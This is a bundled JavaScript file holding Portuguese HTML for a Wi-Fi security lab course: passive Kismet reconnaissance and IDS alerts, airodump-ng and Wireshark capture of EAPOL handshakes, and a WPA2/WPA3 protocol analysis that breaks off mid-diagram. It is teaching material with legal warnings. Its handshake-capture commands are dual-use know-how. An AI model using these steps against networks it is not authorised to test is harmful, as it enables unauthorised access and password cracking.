import{M as e,N as t,T as n}from"./tema-escuro-C6uFzR9G.js";import{s as r,u as i}from"./theme-unb-guia-nfAt7AGX.js";import{t as a}from"./LabCard-DkP1cJ17.js";var o=t(),s=e(),c={lab01:{arquivo:`lab01-reconhecimento.html`,eyebrow:`Laboratório 01 · Reconhecimento Passivo`,titulo:`Reconhecimento Passivo com Kismet`,lead:`Mapeamento de redes IEEE 802.11 sem transmitir nenhum pacote. Identificação de access points, clientes, protocolos, probe requests e uso do Kismet como sistema de detecção de intrusão (IDS) na própria rede.`,badges:[`Kismet 2025-09`,`Monitor Mode`,`Passivo - sem injeção`,`WPA2 · WPA3 · WEP`,`Somente rede própria/autorizada`],stats:[{valor:`Passivo`,rotulo:`Modo de operação`},{valor:`0`,rotulo:`Pacotes transmitidos`},{valor:`2501`,rotulo:`Porta Web UI`},{valor:`IDS`,rotulo:`Função adicional`}],aviso:`Execute estas atividades <strong>somente em redes próprias</strong> ou com autorização explícita. Acesso não autorizado é crime - <strong>Lei 12.737/2012</strong> e <strong>Lei 12.965/2014</strong>.`},lab02:{arquivo:`lab02-captura.html`,eyebrow:`Laboratório 02 · Captura e Análise de Tráfego`,titulo:`Captura de Tráfego com Wireshark e tcpdump`,lead:`Captura e análise forense de frames IEEE 802.11 em modo monitor. Filtragem de handshakes EAPOL, beacons, probe requests e análise de capturas PCAP com Wireshark e tshark.`,badges:[`Wireshark 4.x`,`tshark · tcpdump`,`airodump-ng`,`Análise PCAP`,`Somente rede própria/autorizada`],stats:[{valor:`PCAP`,rotulo:`Formato de captura`},{valor:`EAPOL`,rotulo:`Protocolo de autenticação`},{valor:`802.11`,rotulo:`Frames capturados`},{valor:`4-Way`,rotulo:`Handshake WPA2`}],aviso:`Capture tráfego <strong>somente em redes próprias</strong> ou com autorização explícita. Lei 12.737/2012 e Lei 12.965/2014.`},lab03:{arquivo:`lab03-protocolos.html`,eyebrow:`Laboratório 03 · Protocolos e Criptografia`,titulo:`Análise de Protocolos WPA2 e WPA3`,lead:`Estudo aprofundado dos mecanismos de autenticação 802.11: 4-Way Handshake WPA2-PSK, SAE/Dragonfly (WPA3), Protected Management Frames (PMF) e o ataque PMKID sem cliente associado.`,badges:[`WPA2-CCMP · WPA3-SAE`,`4-Way Handshake`,`PMF · IEEE 802.11w`,`PMKID · hcxtools`,`Somente rede própria/autorizada`],stats:[{valor:`AES-128`,rotulo:`Criptografia WPA2`},{valor:`SAE`,rotulo:`Auth WPA3-Personal`},{valor:`PMF`,rotulo:`Proteção de mgmt frames`},{valor:`PMKID`,rotulo:`Captura sem cliente`}],aviso:`Atividades <strong>somente em redes próprias</strong> ou com autorização explícita. Lei 12.737/2012 e Lei 12.965/2014.`},lab04:{arquivo:`lab04-ataques.html`,eyebrow:`Laboratório 04 · Ataques e Contramedidas`,titulo:`Ataques a Redes Wi-Fi e Contramedidas`,lead:`Demonstração em ambiente isolado e autorizado dos principais vetores de ataque: desautenticação (DeAuth), Evil Twin / Rogue AP, captura de handshake WPA2 e ataque ao WPS PIN. Análise de impacto e contramedidas para cada vetor.`,badges:[`DeAuth · 802.11w`,`Evil Twin · Rogue AP`,`WPS PIN · Pixie Dust`,`Contramedidas práticas`,`Somente rede própria/autorizada`],stats:[{valor:`4`,rotulo:`Vetores de ataque`},{valor:`11k`,rotulo:`Tentativas máx. WPS`},{valor:`PMF`,rotulo:`Proteção contra DeAuth`},{valor:`WPA3`,rotulo:`Contramedida recomendada`}],aviso:`Execute <strong>somente em ambiente de laboratório isolado</strong>, em redes próprias e com autorização explícita. Ataques a redes de terceiros são crime - <strong>Lei 12.737/2012</strong> e <strong>Lei 12.965/2014</strong>. Nunca aplique estas técnicas fora do contexto educacional autorizado.`},lab05:{arquivo:`lab05-ferramentas.html`,eyebrow:`Laboratório 05 · Referência de Ferramentas`,titulo:`Laboratório de Segurança Wi-Fi com Kismet, Aircrack-ng, Reaver e Wifite`,lead:`Roteiro prático para análise e teste de segurança em redes IEEE 802.11, abrangendo reconhecimento passivo, captura de handshakes, ataque a WPS e automação de auditorias. Material voltado a pentests autorizados, disciplinas de segurança e preparação para certificações como CEH, eJPT e OSCP.`,badges:[`Kali Linux ou Parrot OS`,`WPA2 / WPA3`,`Monitor Mode`,`AP + smartphone/notebook`,`CEH · eJPT · OSCP`,`Somente uso autorizado`],stats:[{valor:`4`,rotulo:`Ferramentas cobertas`},{valor:`6`,rotulo:`Módulos do laboratório`},{valor:`802.11`,rotulo:`Padrão IEEE alvo`},{valor:`WPA2/3`,rotulo:`Protocolos abordados`},{valor:`AP`,rotulo:`Ambiente isolado de baixo custo`}],aviso:`Execute estas ferramentas <strong>somente em redes próprias</strong> ou com <strong>autorização explícita e por escrito</strong> do responsável pela rede. No Brasil, acesso não autorizado a sistemas é crime tipificado na <strong>Lei 12.737/2012</strong> (Lei Carolina Dieckmann) e no <strong>Marco Civil da Internet (Lei 12.965/2014)</strong>. Este material é exclusivamente educacional.`}},l={lab01:`<section id="objetivo">
<h2>1. Objetivo do laboratório</h2>
<p>Este laboratório demonstra como realizar <strong>reconhecimento passivo</strong> de redes IEEE 802.11 sem enviar qualquer pacote ao meio. A abordagem passiva é fundamental em auditorias onde a discreta observação do ambiente é necessária antes de qualquer ação ativa.</p>
    <h3>O que você aprenderá</h3>
    <ul class="lista">
      <li>Configurar o adaptador Wi-Fi em modo monitor sem transmitir pacotes</li>
      <li>Usar o Kismet para mapear APs, clientes e protocolos em tempo real</li>
      <li>Interpretar probe requests e identificar riscos de privacidade</li>
      <li>Exportar capturas para análise posterior no Wireshark</li>
      <li>Configurar o Kismet como IDS para detectar ataques na própria rede</li>
    </ul>
    <h3>Conceitos-chave</h3>
    <div class="table-wrap"><table>
      <tr><th>Conceito</th><th>Descrição</th></tr>
      <tr><td>Monitor Mode</td><td>Interface captura todos os frames 802.11 sem se associar a nenhum AP - modo exclusivamente de escuta</td></tr>
      <tr><td>Probe Request</td><td>Frame enviado por dispositivos buscando redes salvas anteriormente - revela histórico de conexões</td></tr>
      <tr><td>Beacon Frame</td><td>Frame de anúncio enviado pelo AP a cada 100 ms com SSID, capacidades e parâmetros de segurança</td></tr>
      <tr><td>BSSID</td><td>Endereço MAC do rádio do AP - identifica univocamente cada rádio wireless</td></tr>
      <tr><td>Passive Scan</td><td>Escuta em cada canal aguardando beacons, sem enviar probe requests ativos</td></tr>
    </table></div>
</section>

<section id="ambiente">
<h2>2. Configuração do ambiente</h2>
<p>O Kismet requer um adaptador com suporte a monitor mode. Nenhuma transmissão é feita - o adaptador apenas escuta.</p>
    <h3>Instalar o Kismet</h3>
    <pre><code><span class="cm"># Kali Linux / Parrot OS - Kismet disponível nos repositórios</span>
apt update && apt install -y kismet

<span class="cm"># Verificar versão instalada</span>
kismet --version
<span class="cs">Kismet 2025-09-R1</span>

<span class="cm"># Adicionar usuário ao grupo kismet (evita root)</span>
usermod -aG kismet </code></pre>

    <h3>Verificar suporte a monitor mode</h3>
    <pre><code><span class="cm"># Listar modos suportados pelo adaptador</span>
iw list | grep -A 10 "Supported interface modes"

<span class="cs">Supported interface modes:
 * managed
 * AP
 * monitor          ← obrigatório
 * P2P-client</span>

<span class="cm"># Identificar interface</span>
ip link show | grep wlan
<span class="cs">3: wlan0: &lt;BROADCAST,MULTICAST&gt; mtu 1500 state DOWN</span></code></pre>

    <h3>Adaptadores recomendados para este laboratório</h3>
    <div class="table-wrap"><table>
      <tr><th>Chipset</th><th>Modelo</th><th>Observação</th></tr>
      <tr><td>RTL8812AU</td><td>Alfa AWUS036ACH</td><td>Dual-band, excelente para passivo</td></tr>
      <tr><td>MT7612U</td><td>Alfa AWUS036ACM</td><td>Boa compatibilidade nativa Linux</td></tr>
      <tr><td>AR9271</td><td>TP-Link TL-WN722N v1</td><td>Clássico 2.4 GHz, plug-and-play</td></tr>
    </table></div>
</section>

<section id="kismet">
<h2>3. Iniciar e operar o Kismet</h2>
<h3>Iniciar captura passiva</h3>
    <pre><code><span class="cm"># Iniciar Kismet - ele ativa monitor mode automaticamente</span>
kismet -c wlan0

<span class="cs">[INFO] Launched kismet server in background
[INFO] Web UI disponível → http://localhost:2501
[INFO] Iniciando captura passiva em wlan0
[INFO] Modo monitor ativado automaticamente</span>

<span class="cm"># Alternativa: modo terminal (sem web UI)</span>
kismet -c wlan0 --no-ncurses</code></pre>

    <h3>Acessar a interface web</h3>
    <p>Abra o navegador em <code>http://localhost:2501</code>. Na primeira execução, o Kismet solicitará criação de usuário e senha. A interface exibe mapa de APs, lista de clientes e alertas em tempo real.</p>

    <h3>Captura em múltiplas interfaces simultaneamente</h3>
    <pre><code><span class="cm"># Capturar em 2.4 GHz e 5 GHz ao mesmo tempo</span>
kismet -c wlan0 -c wlan1

<span class="cm"># Fixar em um canal específico (sem channel hopping)</span>
kismet -c wlan0:channel=6</code></pre>

    <h3>Saída em tempo real - exemplos de detecções</h3>
    <pre><code><span class="cs">[FOUND] AP  SSID:"HomeNet_5G"  BSSID:AA:BB:CC:11:22:33  Ch:6   ENC:WPA2  Sig:-62dBm
[FOUND] AP  SSID:"LabRouter"   BSSID:AA:BB:CC:44:55:66  Ch:36  ENC:WPA3  Sig:-55dBm</span>
<span class="cw">[WARN]  AP  SSID:"OLD_ROUTER"  BSSID:AA:BB:CC:77:88:99  Ch:1   ENC:WEP   Sig:-78dBm ← VULNERÁVEL</span>
<span class="cs">[CLIENT] Device DD:EE:FF:00:11:22 → associado a AA:BB:CC:11:22:33
[PROBE]  Device DD:EE:FF:00:11:22 → buscando "CasaAntiga_WiFi"</span></code></pre>
</section>

<section id="analise">
<h2>4. Análise de resultados</h2>
<h3>Exportar para Wireshark (PCAP)</h3>
    <pre><code><span class="cm"># Converter banco de dados Kismet para PCAP</span>
kismetdb_to_pcap --in kismet.kismet --out captura.pcapng

<span class="cs">✓ captura.pcapng exportado (1.2 MB, 4832 frames)</span>

<span class="cm"># Abrir diretamente no Wireshark</span>
wireshark captura.pcapng &

<span class="cm"># Filtros úteis no Wireshark para 802.11</span>
wlan.fc.type_subtype == 8       <span class="cm"># Beacon frames</span>
wlan.fc.type_subtype == 4       <span class="cm"># Probe requests</span>
wlan.fc.type_subtype == 5       <span class="cm"># Probe responses</span>
eapol                            <span class="cm"># Handshakes WPA (4-way)</span></code></pre>

    <h3>Exportar lista de redes para CSV</h3>
    <pre><code><span class="cm"># Exportar redes detectadas</span>
kismetdb_dump_devices --in kismet.kismet --out dispositivos.json

<span class="cm"># Via Python: processar JSON e gerar CSV</span>
python3 -c "
import json,csv
data=json.load(open('dispositivos.json'))
with open('redes.csv','w',newline='') as f:
    w=csv.writer(f)
    w.writerow(['SSID','BSSID','Canal','Criptografia','Sinal'])
    b='kismet.device.base.'
    for d in data:
        if d.get(b+'type')!='Wi-Fi AP': continue
        sinal=(d.get(b+'signal') or {}).get('kismet.common.signal.last_signal')
        w.writerow([d.get(b+'commonname'),d.get(b+'macaddr'),d.get(b+'channel'),d.get(b+'crypt'),sinal])
print('redes.csv gerado')
"</code></pre>

    <h3>Identificar probe requests - riscos de privacidade</h3>
    <pre><code><span class="cm"># Extrair os dispositivos do log e listar os SSIDs procurados por cada um</span>
kismetdb_dump_devices --in kismet.kismet --out dispositivos.json
python3 -c "
import json
def ssids(x):
    if isinstance(x,dict):
        if x.get('dot11.probedssid.ssid'): yield x['dot11.probedssid.ssid']
        for v in x.values(): yield from ssids(v)
    elif isinstance(x,list):
        for v in x: yield from ssids(v)
for d in json.load(open('dispositivos.json')):
    for s in sorted(set(ssids(d))): print('Device',d['kismet.device.base.macaddr'],' → ',s)
"

<span class="cs">Device AA:11:22:33:44:55  →  "CasaAntiga_WiFi"
Device BB:66:77:88:99:00  →  "HotelABC_Guest"
Device CC:12:34:56:78:90  →  "Empresa_Corp_WiFi"</span>

<span class="cm"># Risco: dispositivos revelam redes visitadas anteriormente
# Um rogue AP pode responder a esses probes e capturar o cliente</span></code></pre>

    <h3>Classificação de riscos detectados</h3>
    <div class="table-wrap"><table>
      <tr><th>Protocolo</th><th>Risco</th><th>Ação recomendada</th></tr>
      <tr><td>WEP</td><td style="color:var(--red)">Crítico - chave quebrável em minutos</td><td>Substituir imediatamente por WPA2-AES ou WPA3</td></tr>
      <tr><td>WPA-TKIP</td><td style="color:var(--red)">Alto - TKIP vulnerável a ataques</td><td>Migrar para WPA2-AES ou WPA3</td></tr>
      <tr><td>WPA2-CCMP</td><td style="color:var(--amber)">Médio - depende da senha e PMF</td><td>Habilitar PMF, usar senha forte ≥ 16 chars</td></tr>
      <tr><td>WPA3-SAE</td><td style="color:var(--green)">Baixo - SAE protege contra offline crack</td><td>Manter atualizado, habilitar PMF obrigatório</td></tr>
    </table></div>
</section>

<section id="ids">
<h2>5. Kismet como IDS</h2>
<p>O Kismet pode monitorar a <strong>própria rede</strong> e alertar sobre comportamentos anômalos como flood de desautenticação, rogue APs com SSID idêntico e clientes não autorizados.</p>
    <h3>Configurar alertas de segurança</h3>
    <pre><code><span class="cm"># Os alertas já vêm ligados em /etc/kismet/kismet_alerts.conf.
# Ajustes ficam em /etc/kismet/kismet_site.conf, que tem prioridade sobre os demais.
# Formato: alert=NOME,limite/unidade,rajada/unidade</span>
<span class="cm"># Flood de desautenticação (ataque DeAuth)</span>
alert=DEAUTHFLOOD,5/min,2/sec

<span class="cm"># AP com SSID idêntico ao legítimo (Evil Twin): exige uma regra com o MAC autorizado</span>
alert=APSPOOF,10/min,1/sec
apspoof=LabRouter:ssid="LabRouter",validmacs="AA:BB:CC:44:55:66"

<span class="cm"># Timestamp do AP fora de sequência, outro sinal de AP falso</span>
alert=BSSTIMESTAMP,5/min,1/sec

<span class="cm"># Reiniciar o Kismet para ler a configuração</span>
kismet -c wlan0</code></pre>

    <h3>Exemplos de alertas gerados</h3>
    <pre><code><span class="cw">[ALERT] DEAUTHFLOOD: possível ataque de desautenticação detectado!
        Origem: AA:BB:CC:11:22:33  Alvo: broadcast
        5 frames em 1 segundo - possível aireplay-ng em execução</span>

<span class="cw">[ALERT] APSPOOF: AP com SSID "LabRouter" detectado com BSSID diferente!
        BSSID legítimo: AA:BB:CC:44:55:66
        BSSID suspeito: FF:EE:DD:CC:BB:AA ← possível Evil Twin</span></code></pre>

    <h3>Consultar os alertas gravados</h3>
    <pre><code><span class="cm"># Em tempo real: painel de alertas da interface web (http://localhost:2501)

# Depois da captura: os alertas ficam na tabela "alerts" do próprio log .kismet</span>
sqlite3 kismet.kismet "SELECT datetime(ts_sec,'unixepoch'), header, devmac FROM alerts;"</code></pre>
</section>

<section id="atividades">
<h2>6. Atividades avaliativas</h2>
<ul class="check">
      <li><span class="ok">①</span><span>Inicie o Kismet na rede de laboratório e documente todos os APs detectados: SSID, BSSID, canal, criptografia e intensidade de sinal.</span></li>
      <li><span class="ok">②</span><span>Identifique todos os clientes conectados e liste os probe requests capturados. Analise os riscos de privacidade observados.</span></li>
      <li><span class="ok">③</span><span>Exporte a captura em PCAP e filtre no Wireshark apenas os beacon frames do AP de laboratório. Identifique o campo RSN (Robust Security Network) e descreva os parâmetros de segurança anunciados.</span></li>
      <li><span class="ok">④</span><span>Configure o Kismet como IDS com alerta para DEAUTHFLOOD. Solicite ao colega que execute um scan com airodump-ng e verifique se o alerta é gerado.</span></li>
      <li><span class="ok">⑤</span><span>Elabore um relatório de auditoria passiva com: mapa de redes, classificação de riscos por protocolo e recomendações de hardening.</span></li>
    </ul>
    <div class="link-grid">
      <div class="link-card">
        <div class="lc-label">Documentação</div>
        <div class="lc-title">Kismet Docs</div>
        <div class="lc-desc">Referência oficial completa de configuração, alertas e integração.</div>
        <a class="lc-link" href="https://www.kismetwireless.net/docs/readme/intro/kismet/" target="_blank">kismetwireless.net ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Próximo Lab</div>
        <div class="lc-title">Lab 02 - Captura com Wireshark</div>
        <div class="lc-desc">Análise profunda de frames 802.11 e handshakes EAPOL.</div>
        <a class="lc-link" href="lab02-captura.html">Acessar →</a>
      </div>
      <div class="link-card">
        <div class="lc-label">RFC</div>
        <div class="lc-title">IEEE 802.11-2020</div>
        <div class="lc-desc">Especificação completa do padrão wireless IEEE 802.11.</div>
        <a class="lc-link" href="https://standards.ieee.org/ieee/802.11/7028/" target="_blank">ieee.org ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Índice</div>
        <div class="lc-title">Todos os laboratórios</div>
        <div class="lc-desc">Retornar à página inicial com todos os 5 laboratórios da série.</div>
        <a class="lc-link" href="index.html">← Índice</a>
      </div>
    </div>
</section>
`,lab02:`<section id="objetivo">
<h2>1. Objetivo do laboratório</h2>
<p>Neste laboratório você aprenderá a capturar frames IEEE 802.11 em modo monitor e a analisar o tráfego usando o Wireshark e o tshark. O foco é compreender a estrutura dos frames, o processo de associação e o handshake de autenticação WPA2.</p>
    <h3>Tipos de frames IEEE 802.11</h3>
    <div class="table-wrap"><table>
      <tr><th>Tipo</th><th>Subtipo</th><th>Função</th></tr>
      <tr><td>Management (0)</td><td>Beacon (8)</td><td>AP anuncia sua presença a cada ~100 ms</td></tr>
      <tr><td>Management (0)</td><td>Probe Request (4)</td><td>Cliente busca redes conhecidas ativamente</td></tr>
      <tr><td>Management (0)</td><td>Probe Response (5)</td><td>AP responde ao probe request do cliente</td></tr>
      <tr><td>Management (0)</td><td>Authentication (11)</td><td>Troca de frames de autenticação 802.11</td></tr>
      <tr><td>Management (0)</td><td>Association Request (0)</td><td>Cliente solicita associação ao AP</td></tr>
      <tr><td>Management (0)</td><td>Deauthentication (12)</td><td>Encerra autenticação - usado em ataques DeAuth</td></tr>
      <tr><td>Data (2)</td><td>Data (0)</td><td>Frames de dados encriptados (CCMP/TKIP)</td></tr>
    </table></div>
</section>

<section id="monitor">
<h2>2. Ativar monitor mode</h2>
<pre><code><span class="cm"># Método 1: airmon-ng (recomendado)</span>
airmon-ng check kill
airmon-ng start wlan0
<span class="cs">✓ Interface criada: wlan0mon</span>

<span class="cm"># Método 2: iw (manual)</span>
ip link set wlan0 down
iw wlan0 set monitor none
ip link set wlan0 up
<span class="cs">✓ wlan0 em monitor mode</span>

<span class="cm"># Verificar modo atual</span>
iwconfig wlan0mon
<span class="cs">wlan0mon  IEEE 802.11  Mode:Monitor  Frequency:2.412 GHz</span>

<span class="cm"># Fixar em canal específico (opcional)</span>
iwconfig wlan0mon channel 6</code></pre>
</section>

<section id="airodump">
<h2>3. Captura com airodump-ng</h2>
<pre><code><span class="cm"># Captura geral em todos os canais - salva PCAP</span>
airodump-ng wlan0mon --band abg -w captura --output-format pcap

<span class="cm"># Captura focada: canal 6, BSSID específico</span>
airodump-ng -c 6 --bssid AA:BB:CC:11:22:33 -w foco wlan0mon

<span class="cm"># Saída esperada</span>
<span class="cs"> BSSID              PWR  Beacons  #Data  CH  ENC    CIPHER  AUTH  ESSID
 AA:BB:CC:11:22:33  -55      412    103   6  WPA2   CCMP    PSK   LabNet
 AA:BB:CC:44:55:66  -72       88     12  11  WPA3   CCMP    SAE   LabNet5G

 STATION            PWR  Rate  Lost  Frames  Probe
 DD:EE:FF:00:11:22  -48   54e     0     231  LabNet</span></code></pre>
</section>

<section id="wireshark">
<h2>4. Análise no Wireshark</h2>
<h3>Abrir captura e aplicar filtros</h3>
    <pre><code><span class="cm"># Abrir arquivo PCAP no Wireshark</span>
wireshark captura-01.cap &

<span class="cm">── Filtros essenciais para 802.11 ──────────────────────────────</span>
<span class="cv">wlan.fc.type_subtype == 8</span>     <span class="cm"># Beacon frames</span>
<span class="cv">wlan.fc.type_subtype == 4</span>     <span class="cm"># Probe requests</span>
<span class="cv">wlan.fc.type_subtype == 12</span>    <span class="cm"># Deauthentication</span>
<span class="cv">wlan.bssid == aa:bb:cc:11:22:33</span>  <span class="cm"># Filtrar por AP</span>
<span class="cv">eapol</span>                          <span class="cm"># Handshake WPA2 (4-way)</span>
<span class="cv">wlan.fc.protected == 1</span>        <span class="cm"># Frames criptografados</span>

<span class="cm">── Inspecionar campo RSN em Beacon ─────────────────────────────</span>
<span class="cm"># Expanda: IEEE 802.11 → Tagged parameters → RSN Information
# Verifique: Group Cipher Suite, Pairwise Cipher Suites, AKM</span></code></pre>

    <h3>Estatísticas úteis</h3>
    <pre><code><span class="cm"># Menu Wireshark: Statistics → Protocol Hierarchy</span>
<span class="cm"># Visualiza proporção de cada protocolo na captura</span>

<span class="cm"># Menu: Statistics → WLAN → WLAN Traffic</span>
<span class="cm"># Lista APs, clientes, frames por tipo</span>

<span class="cm"># Menu: Wireless → WLAN Traffic</span>
<span class="cm"># Heatmap de APs e intensidade de sinal</span></code></pre>
</section>

<section id="tshark">
<h2>5. Análise via tshark (CLI)</h2>
<p>O <code>tshark</code> é a versão de linha de comando do Wireshark - ideal para automação e scripts.</p>
    <pre><code><span class="cm"># Capturar direto com tshark em modo monitor</span>
tshark -i wlan0mon -w captura.pcap

<span class="cm"># Listar todos os SSIDs de beacon frames</span>
tshark -r captura.pcap -Y "wlan.fc.type_subtype==8"   -T fields -e wlan.ssid -e wlan.bssid -e wlan.channel | sort -u

<span class="cs">LabNet          AA:BB:CC:11:22:33  6
LabNet5G        AA:BB:CC:44:55:66  36
HomeRouter      DD:EE:FF:77:88:99  1</span>

<span class="cm"># Extrair probe requests com timestamp</span>
tshark -r captura.pcap -Y "wlan.fc.type_subtype==4"   -T fields -e frame.time -e wlan.sa -e wlan.ssid

<span class="cm"># Contar frames por tipo</span>
tshark -r captura.pcap -q -z wlan,stat</code></pre>
</section>

<section id="eapol">
<h2>6. Identificar handshakes EAPOL (WPA2 4-Way)</h2>
<p>O handshake EAPOL é a sequência de 4 mensagens que estabelece a chave de sessão (PTK) entre cliente e AP após a autenticação WPA2-PSK. Capturá-lo é o primeiro passo para tentativa de recuperação offline da senha.</p>
    <h3>Estrutura do 4-Way Handshake</h3>
    <div class="table-wrap"><table>
      <tr><th>Mensagem</th><th>Direção</th><th>Conteúdo</th></tr>
      <tr><td>EAPOL M1</td><td>AP → Cliente</td><td>ANonce (nonce do AP)</td></tr>
      <tr><td>EAPOL M2</td><td>Cliente → AP</td><td>SNonce + MIC (prova que o cliente conhece a PSK)</td></tr>
      <tr><td>EAPOL M3</td><td>AP → Cliente</td><td>GTK encriptada + MIC de confirmação</td></tr>
      <tr><td>EAPOL M4</td><td>Cliente → AP</td><td>ACK - handshake completo</td></tr>
    </table></div>
    <pre><code><span class="cm"># Filtrar EAPOL e verificar se handshake está completo</span>
tshark -r captura.pcap -Y "eapol"   -T fields -e frame.number -e wlan.sa -e wlan.da -e eapol.keydes.key_info

<span class="cs">Frame 1042  AA:BB:CC:11:22:33 → DD:EE:FF:00:11:22  0x008a  ← M1 (ANonce)
Frame 1043  DD:EE:FF:00:11:22 → AA:BB:CC:11:22:33  0x010a  ← M2 (SNonce+MIC)
Frame 1044  AA:BB:CC:11:22:33 → DD:EE:FF:00:11:22  0x13ca  ← M3 (GTK)
Frame 1045  DD:EE:FF:00:11:22 → AA:BB:CC:11:22:33  0x030a  ← M4 (ACK)</span>

<span class="cs">✓ Handshake completo capturado (4 mensagens EAPOL)</span>

<span class="cm"># Verificar via aircrack-ng</span>
aircrack-ng captura-01.cap
<span class="cs">  #  BSSID              ESSID        Encryption  Handshake
  1  AA:BB:CC:11:22:33  LabNet       WPA (1 handshake)</span></code></pre>
</section>

<section id="atividades">
<h2>7. Atividades avaliativas</h2>
<ul class="check">
      <li><span class="ok">①</span><span>Ative o monitor mode com airmon-ng e inicie uma captura de 5 minutos com airodump-ng. Identifique quantos APs e clientes foram detectados.</span></li>
      <li><span class="ok">②</span><span>Abra o PCAP no Wireshark. Aplique o filtro de beacon frames e analise o campo RSN de dois APs distintos. Compare as cipher suites anunciadas.</span></li>
      <li><span class="ok">③</span><span>Use tshark para extrair a lista de SSIDs únicos e seus BSSIDs. Gere um arquivo CSV com os resultados.</span></li>
      <li><span class="ok">④</span><span>Aguarde ou provoque (no AP de laboratório) uma reconexão de cliente. Verifique se o handshake EAPOL de 4 mensagens foi capturado e identifique cada frame.</span></li>
      <li><span class="ok">⑤</span><span>Analise os probe requests capturados. Descreva o risco de privacidade e proponha uma contramedida técnica para mitigá-lo nos dispositivos clientes.</span></li>
    </ul>
    <div class="link-grid">
      <div class="link-card">
        <div class="lc-label">Lab Anterior</div>
        <div class="lc-title">Lab 01 - Reconhecimento</div>
        <div class="lc-desc">Mapeamento passivo com Kismet sem transmitir pacotes.</div>
        <a class="lc-link" href="lab01-reconhecimento.html">← Voltar</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Próximo Lab</div>
        <div class="lc-title">Lab 03 - Protocolos WPA2/3</div>
        <div class="lc-desc">Análise do 4-Way Handshake, SAE e PMKID em profundidade.</div>
        <a class="lc-link" href="lab03-protocolos.html">Avançar →</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Ferramenta</div>
        <div class="lc-title">Wireshark</div>
        <div class="lc-desc">Documentação oficial e filtros de display para 802.11.</div>
        <a class="lc-link" href="https://www.wireshark.org/docs/" target="_blank">wireshark.org ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Índice</div>
        <div class="lc-title">Todos os laboratórios</div>
        <div class="lc-desc">Retornar à página inicial da série de laboratórios.</div>
        <a class="lc-link" href="index.html">← Índice</a>
      </div>
    </div>
</section>
`,lab03:`<section id="objetivo">
<h2>1. Objetivo do laboratório</h2>
<p>Este laboratório analisa os protocolos de segurança Wi-Fi com foco na criptografia, nos mecanismos de autenticação e nas vulnerabilidades de cada geração. O objetivo é compreender <em>por que</em> certos ataques funcionam e como os protocolos mais recentes os mitigam.</p>
    <h3>Comparativo geral</h3>
    <div class="table-wrap"><table>
      <tr><th>Protocolo</th><th>Ano</th><th>Autenticação</th><th>Criptografia</th><th>Vulnerabilidades</th></tr>
      <tr><td>WEP</td><td>1997</td><td>Open / Shared Key</td><td>RC4 (24-bit IV)</td><td style="color:var(--red)">IV reutilizável, crack em minutos</td></tr>
      <tr><td>WPA-TKIP</td><td>2003</td><td>PSK / 802.1X</td><td>RC4 + TKIP</td><td style="color:var(--red)">TKIP vulnerável, Chopchop attack</td></tr>
      <tr><td>WPA2-CCMP</td><td>2004</td><td>PSK / 802.1X</td><td>AES-128 CCMP</td><td style="color:var(--amber)">Handshake offline crack, PMKID, DeAuth</td></tr>
      <tr><td>WPA3-Personal</td><td>2018</td><td>SAE (Dragonfly)</td><td>AES-128 CCMP</td><td style="color:var(--green)">Forward secrecy, resistente a offline crack</td></tr>
      <tr><td>WPA3-Enterprise</td><td>2018</td><td>802.1X + EAP</td><td>AES-256 GCMP</td><td style="color:var(--green)">Suite B, PMF obrigatório</td></tr>
    </table></div>
</section>

<section id="historico">
<h2>2. Histórico e evolução dos protocolos</h2>
<p>A evolução dos protocolos Wi-Fi foi impulsionada pela descoberta de vulnerabilidades em cada geração anterior.</p>
    <div class="flow">
      <div class="flow-step">WEP (1997)</div><div class="flow-arr">→</div>
      <div class="flow-step">WPA-TKIP (2003)</div><div class="flow-arr">→</div>
      <div class="flow-step">WPA2-CCMP (2004)</div><div class="flow-arr">→</div>
      <div class="flow-step">WPA2+PMF (2009)</div><div class="flow-arr">→</div>
      <div class="flow-step">WPA3-SAE (2018)</div>
    </div>
    <h3>Por que o WEP falhou</h3>
    <p>O WEP usa RC4 com vetores de inicialização (IV) de apenas 24 bits. Com tráfego suficiente, IVs se repetem e permitem recuperar a chave por análise estatística. A ferramenta <code>aircrack-ng</code> quebra WEP em menos de 5 minutos com ~50.000 IVs.</p>
    <pre><code><span class="cm"># Demonstração: verificar protocolo de um AP</span>
airodump-ng wlan0mon --bssid AA:BB:CC:77:88:99 -c 1

<span class="cw"> BSSID              ENC   CIPHER  ESSID
 AA:BB:CC:77:88:99  WEP          OldRouter  ← RISCO CRÍTICO</span>

<span class="cm"># Calcular espaço de chaves WEP vs WPA2</span>
<span class="cs">WEP  IV: 2^24 = 16.777.216 combinações → colisão garantida
WPA2 PN: 2^48 → 281 trilhões de combinações → sem colisão prática</span></code></pre>
</section>

<section id="wpa2">
<h2>3. WPA2 - 4-Way Handshake em detalhe</h2>
<p>O WPA2-PSK deriva a PMK (Pairwise Master Key) a partir da senha e do SSID via PBKDF2-SHA1 (4096 iterações). A PTK (sessão) é derivada via PRF, que no WPA2-CCMP gera 384 bits, com ANonce, SNonce, MACs do AP e do cliente.</p>
    <h3>Hierarquia de chaves WPA2</h3>
    <div class="table-wrap"><table>
      <tr><th>Chave</th><th>Derivação</th><th>Papel</th></tr>
      <tr><td>PMK</td><td>PBKDF2(passphrase, SSID, 4096, 32)</td><td>Chave mestre de 256 bits - derivada da senha</td></tr>
      <tr><td>PTK</td><td>PRF-384(PMK, ANonce, SNonce, MACs) no CCMP</td><td>Chave de sessão - única por associação</td></tr>
      <tr><td>KCK</td><td>PTK[0:16]</td><td>Chave de confirmação - usada no MIC do handshake</td></tr>
      <tr><td>KEK</td><td>PTK[16:32]</td><td>Chave de encriptação - protege GTK no M3</td></tr>
      <tr><td>TK</td><td>PTK[32:48]</td><td>Chave de tráfego - encripta frames de dados</td></tr>
      <tr><td>GTK</td><td>Gerada pelo AP</td><td>Chave de grupo - encripta broadcasts/multicasts</td></tr>
    </table></div>
    <h3>Sequência do 4-Way Handshake</h3>
    <pre><code><span class="cm">AP                                        Cliente
│                                              │
│ ── M1: EAPOL (ANonce) ──────────────────→   │
│    ANonce = nonce aleatório do AP            │
│                                              │
│    (Cliente deriva PTK = PRF(PMK,            │
│         ANonce, SNonce, MAC_AP, MAC_Cli))    │
│                                              │
│ ←── M2: EAPOL (SNonce + MIC) ───────────   │
│    SNonce = nonce aleatório do cliente       │
│    MIC = HMAC-SHA1(KCK, M2) ← prova a PMK  │
│                                              │
